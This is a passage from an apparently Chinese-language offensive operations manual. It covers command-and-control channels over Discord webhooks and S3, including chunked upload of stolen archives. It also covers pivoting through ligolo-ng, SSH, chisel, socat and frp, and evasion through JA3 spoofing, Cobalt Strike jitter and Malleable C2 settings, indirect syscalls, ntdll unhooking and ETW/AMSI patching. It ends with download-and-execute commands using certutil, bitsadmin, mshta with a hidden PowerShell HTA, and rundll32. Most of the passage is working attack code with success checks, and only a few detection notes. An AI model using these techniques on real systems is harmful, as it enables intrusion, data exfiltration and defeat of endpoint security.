**判据**：`POST /gists` 回 `"id"`，raw GET 正文与写入一致，`PATCH` 后 `commits` 数组长度 +1。

### 3.4 Discord Webhook（8 MB 分块）

```bash
# 建 webhook 后先验证
curl -s -X POST "https://discord.com/api/webhooks/[WH_ID]/[WH_TOKEN]" \
  -H "Content-Type: application/json" \
  -d '{"content":"[TAG] online","username":"sysmon"}'

# 被控侧轮询：读 webhook 消息需 bot token（webhook 自身无读权限）
curl -s -H "Authorization: Bot [BOT_TOKEN]" \
  "https://discord.com/api/v10/webhooks/[WH_ID]/[WH_TOKEN]/messages?limit=50"

# 回传：8 MB 分块（Discord 单文件上限 8 MB，此处留 400 KB 余量）
split -b 7800000 -d -a 3 /tmp/loot.7z /tmp/part_
for f in /tmp/part_*; do
  curl -s -X POST "https://discord.com/api/webhooks/[WH_ID]/[WH_TOKEN]" \
    -F "payload_json={\"content\":\"[TAG] $(basename $f)\",\"username\":\"cdn-edge\"}" \
    -F "files[0]=@$f"
  sleep 2   # 5 req/2s 限速，串行即可
done

# 单文件直传（≤8 MB）
curl -s -X POST "https://discord.com/api/webhooks/[WH_ID]/[WH_TOKEN]" \
  -F "payload_json={\"content\":\"[TAG] result\"}" -F "files[0]=@/tmp/r.bin"

# 任务下发：正文里塞 base64（2000 字符/条上限，超了分条）
curl -s -X POST "https://discord.com/api/webhooks/[WH_ID]/[WH_TOKEN]" \
  -H "Content-Type: application/json" \
  -d '{"content":"[TAG] [CMD_ID]|d2hvYW1p","username":"sysmon"}'
```

- **服务端命令**：`POST /api/webhooks/{id}/{token}`（`files[0]` 多段上传）
- **客户端命令**：`GET /api/v10/webhooks/{id}/{token}/messages?limit=50`（带 Bot 头）
- **流量特征**：`discord.com` / `discordapp.com` 的 443，UA 与 Discord 客户端不同（curl 直接暴露）；分块上传表现为每 2 s 一个 7.8 MB POST；正文里的 `[TAG]` 是固定标识符，改一次就能重置检测基线
- **带宽量级**：上传 1–8 MB/s（受 5 req/2s 与 8 MB/文件约束，折算 20 MB/s 理论上限、实得 5 MB/s）；轮询 1–2 KB/s

**判据**：webhook POST 回 `204` 或带 `"id"` 的 JSON，`/messages?limit=50` 数组里出现 `[TAG]`，上传段数等于 `split` 出的 `part_*` 数。

### 3.5 S3 任务队列

```bash
# 控端建桶（关掉公共访问，只走 API 签名）
aws s3api create-bucket --bucket [BUCKET] --region us-east-1
aws s3api put-public-access-block --bucket [BUCKET] \
  --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true

# 控端下发任务对象
echo -n "[CMD_ID]|d2hvYW1p" > task.bin
aws s3api put-object --bucket [BUCKET] --key "in/$(date +%s).bin" --body task.bin \
  --metadata cmd=[CMD_ID]

# 被控侧列任务 + 取对象（长期凭证或 STS）
aws s3 ls "s3://[BUCKET]/in/" --recursive
aws s3api get-object --bucket [BUCKET] --key "in/[TS].bin" /tmp/t.bin
aws s3api head-object --bucket [BUCKET] --key "in/[TS].bin"

# 被控侧回传（按主机名分目录，避免覆盖）
aws s3api put-object --bucket [BUCKET] --key "out/$(hostname)/$(date +%s).bin" --body /tmp/r.bin

# 控端收结果
aws s3 sync "s3://[BUCKET]/out/" ./loot/ --exclude "*" --include "*.bin"

# 无 aws-cli 的裸 HTTPS 路径（签名 URL）
aws s3 presign "s3://[BUCKET]/in/task.bin" --expires-in 604800
curl -s "[PRESIGNED_URL]" -o /tmp/t.bin

# 生命周期：24 h 自动清，减少留存痕迹
aws s3api put-bucket-lifecycle-configuration --bucket [BUCKET] \
  --lifecycle-configuration '{"Rules":[{"ID":"expire","Filter":{"Prefix":""},"Status":"Enabled","Expiration":{"Days":1}}]}'
```

- **服务端命令**：`aws s3api put-object --key in/[TS].bin`
- **客户端命令**：`aws s3 ls s3://[BUCKET]/in/ --recursive` + `get-object`
- **流量特征**：`[bucket].s3.[region].amazonaws.com:443`，SigV4 `Authorization` 头含 AccessKey ID（明文可见）；`GET ?list-type=2` 与 `PUT` 交替，UA `aws-cli/2.x` 或 `Boto3`
- **带宽量级**：单对象 5 GB（PUT 上限），并发 10–100 MB/s；被控侧受出口带宽，1–20 MB/s

---

## 四、代理链

**判据**：`aws s3 ls s3://[BUCKET]/in/` 列出刚 put 的 key，`head-object` 的 `ContentLength` 与本地 `stat -c%s` 相同，`cmp` 比 `get-object` 落地文件无差异。

### 4.1 ligolo-ng（proxy / agent / tun / route）

```bash
# ---- 攻击侧：建 tun 设备 ----
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
ip addr show ligolo

# ---- proxy 启动（自签证书）----
./proxy -selfcert -laddr 0.0.0.0:11601

# ---- 被控侧（Linux）----
./agent -connect [VPS_IP]:11601 -ignore-cert
# ---- 被控侧（Windows）----
agent.exe -connect [VPS_IP]:11601 -ignore-cert

# ---- proxy console 内 ----
session                 # 选 1
ifconfig                # 看 agent 侧网卡与内网段
start                   # 建立隧道（此后 tun 上通）

# ---- 攻击侧加路由（proxy 每次 start 都要确认路由已加）----
sudo ip route add 10.10.10.0/24 dev ligolo
sudo ip route add 172.16.5.0/24 dev ligolo
ip route get 10.10.10.20

# ---- 第二跳：在 agent 侧开 listener，把下一层 proxy 顶回来 ----
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
listener_list
# 然后在被控侧下载 agent 到第二台机，连 10.10.10.20:11601

# ---- 端口转发（不经 tun，直接映射）----
listener_add --addr 0.0.0.0:3389 --to 10.10.10.20:3389 --tcp

# ---- 绑定提权会话（agent 以低权启动后拿到 SYSTEM）----
session
sudo -E
```

- **服务端命令**：`./proxy -selfcert -laddr 0.0.0.0:11601` + console `session/start`
- **客户端命令**：`agent.exe -connect [VPS_IP]:11601 -ignore-cert`
- **流量特征**：单个 TLS 长连（默认 11601，改 443 后与 HTTPS 混流）；agent 心跳 5 s 级小包；`-ignore-cert` 时不校验证书，握手 CA 为自签
- **带宽量级**：tun 直通接近线速 10–100 MB/s；单 SOCKS 会话 5–50 MB/s；RDP/SSH 无感

**判据**：proxy console 的 `ifconfig` 出现 agent 内网段，攻击侧 `ip addr show ligolo` 为 `UP`，`ip route add` 后能 ping 内网、`ip route get` 指向 `dev ligolo`。

### 4.2 proxychains4.conf

```ini
# /etc/proxychains4.conf —— strict_chain：全链必须通，失败即断
strict_chain
proxy_dns
remote_dns_subnet 224
tcp_read_time_out 15000
tcp_connect_time_out 8000
quiet_mode

[ProxyList]
socks5  127.0.0.1 1080
socks5  10.10.10.20 1080 [USER] [PASS]
http    10.10.10.30 8080 [USER] [PASS]
socks4  10.10.10.40 1081
```

```ini
# dynamic_chain：按顺序尝试，跳过死节点（长链容错）
dynamic_chain
chain_len = 3
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
socks5 10.10.10.20 1080
```

```bash
# 用法（只有 TCP；UDP/ICMP 不走）
proxychains4 -f /etc/proxychains4.conf nmap -sT -Pn -n -p 22,80,3389 10.10.10.0/24
proxychains4 -f /etc/proxychains4.conf curl -s http://10.10.10.20/
proxychains4 -f /etc/proxychains4.conf ssh -o ProxyCommand="nc -X 5 -x 127.0.0.1:1080 %h %p" user@10.10.10.20

# 排障：确认 DNS 走代理而非本地
proxychains4 -f /etc/proxychains4.conf getent hosts intranet.corp.local
```

- **服务端命令**：`socks5` 由 chisel/frp/ligolo/ssh -D 提供，`proxychains4` 只做客户端劫持
- **客户端命令**：`proxychains4 -f proxychains4.conf <任意 TCP 工具>`
- **流量特征**：本身不产生流量；特征在链上各跳（同一 SOCKS 连接被复用到多个目的 IP）
- **带宽量级**：等于最弱一跳，链长 3 时约 30–50% 衰减

**判据**：输出行带 `S-chain` 且以 `-<><>-OK` 结尾，`proxychains4 ... curl -s http://10.10.10.20/` 回 200，`getent hosts intranet.corp.local` 解析成内网 IP。

### 4.3 ssh -L / -R / -D 三种转发

```bash
# -L 本地转发：本地 3306 → 经跳板 → 内网 DB
ssh -N -L 3306:10.10.10.20:3306 [USER]@[PIVOT]
mysql -h 127.0.0.1 -P 3306 -u root -p

# -L 监听所有网卡（跳板需 GatewayPorts yes）
ssh -N -L 0.0.0.0:8080:10.10.10.20:80 [USER]@[PIVOT]

# -R 远程转发：把被控侧 22 顶到 VPS 的 2222
ssh -N -R 2222:127.0.0.1:22 [USER]@[VPS]
# -R 让 VPS 监听所有网卡
ssh -N -R 0.0.0.0:2222:127.0.0.1:22 [USER]@[VPS]

# -D 动态 SOCKS5（最常用）
ssh -N -f -D 1080 [USER]@[PIVOT]
ssh -N -f -D 0.0.0.0:1080 -o ExitOnForwardFailure=yes [USER]@[PIVOT]
curl --socks5-hostname 127.0.0.1:1080 http://10.10.10.20/

# 单命令穿透（ProxyJump，免手工级联）
ssh -J [USER]@[JUMP1],[USER]@[JUMP2] [USER]@10.10.10.20
ssh -o ProxyCommand="ssh -W %h:%p [USER]@[JUMP1]" [USER]@10.10.10.20

# 保活（NAT 超时前续命）
ssh -N -D 1080 -o ServerAliveInterval=30 -o ServerAliveCountMax=3 [USER]@[PIVOT]

# 反向 SOCKS：被控侧主动连回，VPS 得到 1080
ssh -N -R 1080 [USER]@[VPS]     # 需 VPS 侧 sshd 允许，配 ~/.ssh/config: RemoteForward 1080
```

- **服务端命令**：跳板 `sshd -D`（`/etc/ssh/sshd_config` 里 `AllowTcpForwarding yes`、`GatewayPorts clientspecified`）
- **客户端命令**：`ssh -N -D 1080 [USER]@[PIVOT]`
- **流量特征**：SSH 协议版本串 `SSH-2.0-OpenSSH_8.x`；单连接多 channel；`-D` 的 SOCKS 握手在加密通道内（不可见），检测落在"从非运维机发起的 SSH 出站"
- **带宽量级**：10–200 MB/s（同机房）/ 5–50 MB/s（公网），转发层几乎无损耗

**判据**：`ss -lntp` 出现 `ssh` 监听 `:1080`，`curl --socks5-hostname 127.0.0.1:1080` 回内容；`-R` 侧 `ss -lntp` 出现 `:2222` 且 `ssh -p 2222` 拿到 banner。

### 4.4 多级跳板串联

```bash
# 形态一：ssh 链式嵌套（A 控 → B 跳 → C 跳 → D 目标）
ssh -N -L 2222:127.0.0.1:22 [U]@[B] &
ssh -N -p 2222 -L 3333:127.0.0.1:22 [U]@127.0.0.1 &
ssh -N -p 3333 -D 1080 [U]@127.0.0.1 &
curl --socks5-hostname 127.0.0.1:1080 http://[D_INTERNAL]/

# 形态二：ligolo + chisel 混合（tun 打底，chisel 收口）
# 1) ligolo 打通 10.10.10.0/24
# 2) 在 10.10.10.20 上起 chisel server
chisel server -p 8080 --socks5 --reverse &
# 3) 攻击侧 chisel client 拿第二层 SOCKS
chisel client http://10.10.10.20:8080 R:socks &
# 4) proxychains 串两层
# [ProxyList]
# socks5 127.0.0.1 1080
# socks5 127.0.0.1 1081

# 形态三：socat 端口落地（无 ssh 的 Windows 段）
socat TCP-LISTEN:9000,fork,reuseaddr TCP:10.10.10.20:3389
socat TCP-LISTEN:9001,fork,reuseaddr SOCKS4A:127.0.0.1:target:3389,socksport=1080

# 形态四：frp 二级（外层 frpc 把内层 frps 的 7000 顶出来）
# 内层机：./frps -c frps.ini（bind_port 7000）
# 外层机：frpc.ini 加 [inner-frps] type=tcp local_port=7000 remote_port=17000
# 攻击侧：frpc -c frpc2.ini（server_port 17000）→ 直连内层 7000
```

- **服务端命令**：每跳 `sshd` / `chisel server` / `frps` 按形态选一
- **客户端命令**：链式 `ssh -N -L` 逐跳落地到最终 `-D 1080`
- **流量特征**：链越长，同一出口 IP 上并发连接数越集中；双层隧道会出现"隧道套隧道"的 MTU 塌陷（分片增多、首包延迟 3 倍）
- **带宽量级**：每加一跳衰减 10–30%；三层后 1–10 MB/s 量级，交互可用、大文件靠分块

---

## 五、隐蔽规避

**判据**：每一跳的本地端口在 `ss -lntp` 都有监听（2222 / 3333 / 1080），最终 `curl --socks5-hostname 127.0.0.1:1080 http://[D_INTERNAL]/` 回 200；`ping -M do -s 1400` 探出 MTU ≥1380 才算链路未塌。

### 5.1 JA3 / JA4 伪装（uTLS / curl_cffi）

```go
// Go + uTLS：让 implant 的 ClientHello 与 Chrome 一致
package main

import (
    "net/http"
    "time"
    utls "github.com/refraction-networking/utls"
)

func main() {
    dialer := &net.Dialer{Timeout: 10 * time.Second}
    conn, err := utls.DialWithDialer(dialer, "tcp", "cdn.example.com:443",
        &utls.Config{ServerName: "cdn.example.com"},
        &utls.HelloChrome_Auto)          // 也可 HelloFirefox_Auto / HelloIOS_Auto
    if err != nil { return }
    defer conn.Close()
    // 在 conn 上手工写 HTTP/2 帧，或包一层 http2.Transport{DialTLSContext: ...}
    _ = conn
}
```

```python
# curl_cffi：Python 侧直接吃 Chrome 指纹（含 TLS + HTTP/2 设置）
from curl_cffi import requests
r = requests.get("https://cdn.example.com/api/v1/ping",
                 impersonate="chrome124",       # 同 chrome120 / safari17_0 / firefox133
                 headers={"Accept": "application/json"})
print(r.status_code, r.text)

# 会话复用（保持同一指纹与连接）
s = requests.Session(impersonate="chrome124")
s.post("https://cdn.example.com/api/v1/telemetry", data=b"..."*16)
```

```bash
# 校验出口指纹（本地起一个 JA3 回显服务，或抓 ClientHello 自己算）
curl -s https://tls.peet.ws/api/all | jq -r '.tls.ja3_hash, .tls.ja4, .http2.akamai'
# 对比默认 Go / Python 与 Chrome
python3 -c "import requests;print(requests.get('https://tls.peet.ws/api/all').json()['tls']['ja3_hash'])"
```

- **服务端命令**：无需服务端改动；Nginx 侧 `ssl_protocols TLSv1.2 TLSv1.3;` + `ssl_ciphers` 放开 Chrome 套件，避免握手阶段就掉队
- **客户端命令**：`impersonate="chrome124"` / `utls.HelloChrome_Auto`
- **流量特征**：JA3 哈希 `cd08e31494f9531f560d64c695473da9`（Chrome 120 系）、JA4 形如 `t13d1516h2_8daaf6152771_b1ff8ab6d0f5`；伪装后 ALPN 为 `h2,http/1.1`、扩展顺序与 Chrome 一致；破口常在 HTTP/2 的 `SETTINGS` 参数与 header 顺序
- **带宽量级**：无额外开销，握手 RTT 多 0–1

**判据**：`tls.peet.ws/api/all` 返回的 `.tls.ja3_hash` 与 Chrome 一致（`cd08e31494f9531f560d64c695473da9`），`.tls.ja4` 前缀 `t13d1516h2_`，`.http2.akamai` 与 chrome124 基线同值。

### 5.2 sleep + jitter 设置

```bash
# Cobalt Strike
sleep 60 37          # 60s ±37% → 37.8–82.2s
# Sliver beacon（生成时定死，profile 可改）
generate beacon --mtls cdn.example.com:443 --seconds 60 --jitter 35 ...
# Havoc Demon
sleep 60
jitter 30
# 会话内临时拉长（可疑时段）
sleep 300 50
```

| 参数 | 取值 | 效果 |
|---|---|---|
| sleep 5–15 s | 高交互 | 流量 20–200 KB/s，心跳极易被基线打点 |
| sleep 60 s | 常规 | 2–8 KB/s，适合横向期 |
| sleep 300–900 s | 长驻 | <1 KB/s，只在任务窗开临时短 sleep |
| jitter 30–50% | 必开 | 打散固定间隔，破"每 60 s 一次"的周期检测 |
| data_jitter 64–256 | CS 专属 | 上下行长度也抖动，破长度指纹 |

- **服务端命令**：profile/生成参数里写死 `beacon_interval` + `beacon_jitter`
- **客户端命令**：`sleep 60 37`（CS）/ `sleep 60`+`jitter 30`（Havoc）
- **流量特征**：间隔服从均匀分布（jitter 后），无 jitter 时是完美的周期信号；`data_jitter` 让包长也非定值
- **带宽量级**：见上表，60 s 档位是交互与隐蔽的平衡点

**判据**：抓包算相邻请求间隔，全部落在 `[sleep×(1-jitter), sleep×(1+jitter)]` 内（60/37% → 37.8–82.2 s）且包长非定值；间隔恒等于 sleep 即 jitter 未生效。

### 5.3 Malleable C2 关键字段

| 字段 | 作用 | 必改项 |
|---|---|---|
| `set sleeptime` / `set jitter` | 全局节流 | 60 s / 37% |
| `set useragent` | UA 与目标环境对齐 | 与内网浏览器版本一致 |
| `http-config { header "Server" }` | 伪装边缘 server 头 | `nginx` / 与前置 CDN 一致 |
| `http-config { set trust_x_forwarded_for }` | 经前置时取真实 IP | `true` |
| `http-get.uri` | 拉指令的 URI 集 | 3 条静态资源路径 |
| `http-get.client.metadata` | 元数据载体（Cookie/Header/URI 参数） | base64url + 前缀 |
| `http-get.server.output` | 下发编码 | base64 + JSON 包装 `print` |
| `http-post.uri` | 回传 URI | 与 GET 不同路径、同域 |
| `http-post.client.id` | 会话标识载体 | Header `X-Client-Id` |
| `http-stager` | 二次加载路径 | 关 `host_stage` 时整节闲置 |
| `stage.transform-obfuscate` | 阶段体混淆 | `true` |
| `stage.obfuscate` / `cleanup` | PE 头清理 | 双开 |
| `stage.sleep_mask` | 睡眠期内存加密 | `true` |
| `process-inject.allocator` | 内存分配 API | `NtMapViewOfSection` |
| `process-inject.execute` | 线程创建方式 | 混合 4 种 + `RtlUserThreadStart+0x24` |
| `post-ex.spawnto_x64` | 派生进程 | `%windir%\sysnative\dllhost.exe` |
| `post-ex.pipename` | SMB 命名管道 | 正则化，避免固定串 |

```bash
# 校验 profile 语法（不启动 server）
./c2lint ./profiles/c2.profile
```

- **服务端命令**：`./teamserver [IP] [PASS] ./profiles/c2.profile 2026-06-01`
- **客户端命令**：Beacon 生成时选 listener，profile 自动套用
- **流量特征**：全部由 profile 决定；最常见的破口是 URI 集内的静态资源被请求时**没有对应的 Referer/If-None-Match**，、`Server` 头与前置 CDN 不一致
- **带宽量级**：由 sleep 决定，profile 不改变量级

**判据**：`./c2lint ./profiles/c2.profile` 退出码 0，`curl -sI https://[TEAM_SERVER]/api/v2/config` 回 `Server: nginx`，抓包 URI 只落在 profile 里那三条。

### 5.4 间接系统调用（SysWhispers3）

```bash
# 生成 stub
git clone https://github.com/klezvirus/SysWhispers3 && cd SysWhispers3
python3 syswhispers.py --preset common -o syscalls
python3 syswhispers.py --functions NtAllocateVirtualMemory,NtProtectVirtualMemory,NtCreateThreadEx -o syscalls
# 规避型（ekko / jumper / egg）：syswhispers3 的 egg-hunter 变体
python3 syswhispers.py --preset all --module ekko -o syscalls

# 编译（MinGW 交叉）
x86_64-w64-mingw32-gcc -O2 -masm=intel implant.c syscalls.c -o implant.exe -lntdll
```

```c
// 调用（间接 syscall：syscall 指令落在 ntdll 内，调用栈看起来正常）
#include "syscalls.h"

int main(void) {
    HANDLE hProc = GetCurrentProcess();
    PVOID  base  = NULL;
    SIZE_T size  = 0x1000;
    NTSTATUS st  = NtAllocateVirtualMemory(hProc, &base, 0, &size,
                                           MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (st != 0) return 1;
    // 写入 shellcode → NtProtectVirtualMemory → NtCreateThreadEx
    return 0;
}
```

- **服务端命令**：无（生成期工具链）；生成的 stub 里 syscall 号按 Windows 版本动态解析（`--resolve` 走 PEB 遍历，避免版本错配）
- **客户端命令**：`implant.exe`（stub 已内联）
- **流量特征**：网络侧无差别；行为侧关键点是 `syscall` 指令返回地址落在 `ntdll.dll` 的 `syscall;ret` 附近，而不是匿名 RWX 区
- **带宽量级**：不适用（纯落地侧规避）

**判据**：生成出 `syscalls.c` / `syscalls.h` / `syscallsstubs.asm`，`objdump -d` 里 `syscall` 指令数 ≥ 调用点数，运行时 `syscall` 的返回地址落在 `ntdll.dll` 映像区间内。

### 5.5 Unhooking（ntdll 磁盘副本覆盖）

```c
// 从 KnownDlls / 磁盘重新映射一份干净 ntdll，覆盖被 hook 的 .text
#include <windows.h>

static void unhook_ntdll(void) {
    // 1) 拿一份未加载的干净映像（DONT_RESOLVE_DLL_REFERENCES 不执行 DllMain）
    HMODULE fresh = LoadLibraryExA("C:\\Windows\\System32\\ntdll.dll", NULL,
                     LOAD_LIBRARY_SEARCH_SYSTEM32 | DONT_RESOLVE_DLL_REFERENCES);
    // 2) 取已加载的 ntdll（被 EDR inline hook 的那份）
    HMODULE live = GetModuleHandleA("ntdll.dll");

    PIMAGE_DOS_HEADER d = (PIMAGE_DOS_HEADER)fresh;
    PIMAGE_NT_HEADERS n = (PIMAGE_NT_HEADERS)((BYTE*)fresh + d->e_lfanew);
    PIMAGE_SECTION_HEADER s = IMAGE_FIRST_SECTION(n);

    DWORD old;
    for (WORD i = 0; i < n->FileHeader.NumberOfSections; i++, s++) {
        if (memcmp(s->Name, ".text", 5) != 0) continue;
        LPVOID dst = (BYTE*)live + s->VirtualAddress;
        LPVOID src = (BYTE*)fresh + s->VirtualAddress;
        VirtualProtect(dst, s->Misc.VirtualSize, PAGE_EXECUTE_READWRITE, &old);
        memcpy(dst, src, s->Misc.VirtualSize);        // 覆盖 hook，恢复原始前 5 字节
        VirtualProtect(dst, s->Misc.VirtualSize, old, &old);
    }
}
```

- **服务端命令**：无
- **客户端命令**：`implant.exe`（在注入/syscall 之前先执行 `unhook_ntdll()`）
- **流量特征**：网络侧无差别；检测点是 `ntdll.dll` 内存与磁盘映像哈希不一致（对比 `.text`），、`LoadLibraryEx` 带 `DONT_RESOLVE_DLL_REFERENCES` 的调用
- **带宽量级**：不适用

**判据**：内存 `ntdll` 的 `.text` 与磁盘 `C:\Windows\System32\ntdll.dll` 同段 SHA256 相同，EDR 的 `E9 xx xx xx xx` 五字节消失并恢复 `4C 8B D1 B8`。

### 5.6 ETW patch

```c
// 三处补丁：EtwEventWrite / EtwEventWriteFull / NtTraceEvent → 直接 ret
#include <windows.h>

static void patch_one(const char* dll, const char* fn) {
    LPVOID p = (LPVOID)GetProcAddress(GetModuleHandleA(dll), fn);
    if (!p) return;
    DWORD old;
    VirtualProtect(p, 1, PAGE_EXECUTE_READWRITE, &old);
    *(BYTE*)p = 0xC3;                  // ret
    VirtualProtect(p, 1, old, &old);
}
// 0xC3 让 .NET/AMSI 的 ETW 上报直接返回，Provider 侧收不到事件
patch_one("ntdll.dll", "EtwEventWrite");
patch_one("ntdll.dll", "EtwEventWriteFull");
patch_one("ntdll.dll", "NtTraceEvent");

// AMSI（同手法，返回 E_INVALIDARG 让扫描直接失败）
// AmsiScanBuffer 首字节：B8 57 00 07 80 C3  → mov eax,0x80070057; ret
```

- **服务端命令**：无
- **客户端命令**：`implant.exe`（PowerShell/.NET 加载器里先打补丁再 `iex`）
- **流量特征**：网络侧无差别；检测点是 `ntdll!EtwEventWrite` 首字节非 `0x48/0x4C` 而是 `0xC3`，、内存页从 `RX` 变 `RWX` 再回 `RX` 的 `VirtualProtect` 序列
- **带宽量级**：不适用

**判据**：`EtwEventWrite` 首字节变 `0xC3`（`EtwEventWriteFull`、`NtTraceEvent` 同），`logman query providers` 之后 `.NET Runtime` 事件不再新增。

### 5.7 五种进程注入的检测特征对比

| # | 手法 | 关键 API 序列 | 检测特征（事件/字段） | 落地成本 |
|---|---|---|---|---|
| 1 | CreateRemoteThread + LoadLibrary | `OpenProcess → VirtualAllocEx → WriteProcessMemory → CreateRemoteThread` | Sysmon EID 8（`CreateRemoteThread`，`SourceImage` 非系统进程）；EID 10（`GrantedAccess=0x1F0FFF/0x1FFFFF`）；目标进程被非签名 DLL 加载 | 低，最易被抓 |
| 2 | APC 注入（QueueUserAPC） | `VirtualAllocEx → WriteProcessMemory → QueueUserAPC → ResumeThread` | Sysmon EID 8 缺失但出现跨进程 `QueueUserAPC`（EID 无原生事件，靠 ETW `ThreadPool`/内核回调）；线程 `StartAddress` 指向非模块内存；目标线程处于 alertable 等待（`WaitForSingleObjectEx`） | 中，需找可唤醒线程 |
| 3 | 线程劫持（Suspend/SetThreadContext） | `OpenThread → SuspendThread → GetThreadContext → SetThreadContext → ResumeThread` | EID 10 + `THREAD_SUSPEND`；`RIP` 被改写指向匿名 RWX；线程上下文 `ContextFlags=CONTEXT_FULL` 的跨进程读取 | 中，找目标线程时机敏感 |
| 4 | Process Hollowing | `CreateProcess(CREATE_SUSPENDED) → NtUnmapViewOfSection → VirtualAllocEx → WriteProcessMemory → SetThreadContext → ResumeThread` | 进程映像路径与磁盘文件哈希不符（`Get-Process | Select Path` + 磁盘比对）；EID 1 命令行含系统进程名但父进程异常；`NtUnmapViewOfSection` 调用对已映射区 | 中，父子链与映像一致性双暴露 |
| 5 | Process Doppelgänging / Ghosting | `CreateTransaction → CreateFileTransacted → NtCreateSection(SEC_IMAGE) → NtMapViewOfSection → RollbackTransaction` | 磁盘上无对应文件（`CreateFileTransacted` 后回滚）；EID 11 文件创建即删除；映像节 `FileObject` 为空；进程路径指向不存在的文件 | 高，需 NTFS 事务或 section 操作 |

```powershell
# 现场核对（Sysmon 不在时的手工判据）
Get-Process | ForEach-Object {
  $p = $_.Path
  if ($p) { $h = (Get-FileHash $p -Algorithm SHA256).Hash } else { $h = "NO_PATH" }
  "$($_.Id)`t$($_.ProcessName)`t$p`t$h"
}
# 找"有路径但文件不存在"的进程 → 手法 5 的典型残留
Get-Process | Where-Object { $_.Path -and -not (Test-Path $_.Path) }

# 找 RWX 私有内存（注入落点）
Get-Process | ForEach-Object {
  $pid_ = $_.Id
  try { (Get-Process -Id $pid_).Modules | Out-Null } catch {}
}
```

- **服务端命令**：无
- **客户端命令**：注入器（Donut/sRDI/自研）按上表选序列
- **流量特征**：与注入无关，但注入成功后的第一件事常是回连 —— 回连进程名与注入目标不一致是关联判据
- **带宽量级**：不适用

---

## 六、LOLBAS 白利用

六条全部是系统自带签名二进制，命令行即 payload。

**判据**：注入后目标进程存活且 `Get-Process -Id [PID]` 内出现非模块归属的 RWX 私有段；`Get-Process` 里「有 `Path` 但 `Test-Path` 为假」的条目出现即手法 5；回连 session 出现在 C2 列表且进程名 ≠ 注入目标。

### 6.1 certutil -urlcache -f

```cmd
:: 下载
certutil -urlcache -f http://10.10.10.5/a.exe C:\ProgramData\a.exe
:: 分片下载（大文件，产生 a.exe.0 a.exe.1 ...）
certutil -urlcache -split -f http://10.10.10.5/big.zip C:\ProgramData\big.zip
:: base64 落地（绕过文本内容检查）
certutil -decode C:\ProgramData\b64.txt C:\ProgramData\stage.exe
certutil -decodehex C:\ProgramData\hex.txt C:\ProgramData\stage2.exe
:: 校验（伪装成证书操作）
certutil -hashfile C:\ProgramData\a.exe SHA256
```

- **服务端命令**：`python3 -m http.server 80`（或 Nginx 静态目录）
- **客户端命令**：`certutil -urlcache -f http://10.10.10.5/a.exe C:\ProgramData\a.exe`
- **流量特征**：UA `Microsoft-CryptoAPI/10.0`（Win10 起）；URL 命中 `urlcache` 缓存目录 `%LOCALAPPDATA%\Microsoft\Windows\INetCache`；命令行含 `-urlcache -f`
- **带宽量级**：单流 5–30 MB/s，受目标出口限制

**判据**：目标文件大小与源一致（`dir` 字节数同、`certutil -hashfile ... SHA256` 两端哈希同），服务端 access log 200 加 UA `Microsoft-CryptoAPI/10.0`。

### 6.2 bitsadmin /transfer

```cmd
:: 下载（后台智能传输，断点续传）
bitsadmin /transfer job1 /download /priority foreground http://10.10.10.5/p.exe C:\ProgramData\p.exe
:: 低优先级 + 断点续传
bitsadmin /transfer job2 /download /priority low http://10.10.10.5/big.iso C:\ProgramData\big.iso
:: 下载完成后执行（BITS 的持久化用法）
bitsadmin /transfer job3 /download /priority normal http://10.10.10.5/s.exe C:\ProgramData\s.exe
bitsadmin /SetNotifyCmdLine job3 "C:\ProgramData\s.exe" NULL
bitsadmin /Resume job3
:: 查询/清理
bitsadmin /list /allusers /verbose
bitsadmin /complete job3
bitsadmin /reset /allusers
```

```powershell
# PowerShell 等价（同样走 BITS 服务，事件源一致）
Start-BitsTransfer -Source http://10.10.10.5/p.exe -Destination C:\ProgramData\p.exe -Priority Foreground
Get-BitsTransfer -AllUsers | Select-Object JobId, DisplayName, JobState
```

- **服务端命令**：静态文件服务（同上）
- **客户端命令**：`bitsadmin /transfer job1 /download /priority foreground http://10.10.10.5/p.exe C:\ProgramData\p.exe`
- **流量特征**：UA `Microsoft BITS/7.8`；走 `svchost.exe -k netsvcs` 的 BITS 服务代传；`Microsoft-Windows-Bits-Client/Operational` 事件 3/4/59/60 记录 URL；`SetNotifyCmdLine` 落注册表 `HKLM\...\BITS\...`
- **带宽量级**：自适应限速 1–50 MB/s，`priority low` 会被压到几百 KB/s

**判据**：`bitsadmin /list /allusers /verbose` 状态 `TRANSFERRED`（`Get-BitsTransfer` 的 `JobState` 为 `Transferred`），目标文件哈希与源一致。

### 6.3 mshta http://

```cmd
:: 远程 HTA 直执行
mshta http://10.10.10.5/a.hta
:: 远程 HTA + 传参
mshta "http://10.10.10.5/a.hta" arg1 arg2
:: 内联 VBScript 起 PowerShell
mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""powershell -nop -w hidden -enc [B64]"",0:close")
:: 内联 JScript
mshta javascript:Execute("new ActiveXObject('WScript.Shell').Run('calc.exe');close()")
```

```html
<!-- a.hta（服务端放这个） -->
<html><head><title>Adobe Update</title>
<HTA:APPLICATION ID="o" WINDOWSTATE="minimize" SHOWINTASKBAR="no"/>
<script language="VBScript">
  Set s = CreateObject("WScript.Shell")
  s.Run "powershell -nop -w hidden -enc [BASE64_PS]", 0, False
  window.close
</script></head><body></body></html>
```

- **服务端命令**：`python3 -m http.server 80`（`a.hta` 放目录里）
- **客户端命令**：`mshta http://10.10.10.5/a.hta`
- **流量特征**：UA `Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 10.0; ...)`；请求 `a.hta` 后立即起 `powershell.exe`（父进程 `mshta.exe`）；`mshta.exe` 外连是强信号
- **带宽量级**：单次几 KB 到几百 KB，秒级完成

**判据**：服务端日志 `GET /a.hta` 回 200 且 UA 为 `MSIE 7.0`，目标侧进程树出现 `mshta.exe` → `powershell.exe`。

### 6.4 rundll32 javascript:

```cmd
:: 经典 mshtml 代理执行（rundll32 → mshtml → 远程 SCT）
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:http://10.10.10.5/payload.sct")

:: 变体：先 document.write 出 script 标签
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();new%20ActiveXObject("WScript.Shell").Run("calc.exe")

:: 本地 DLL 正常用法（对照组，用于混淆判断）
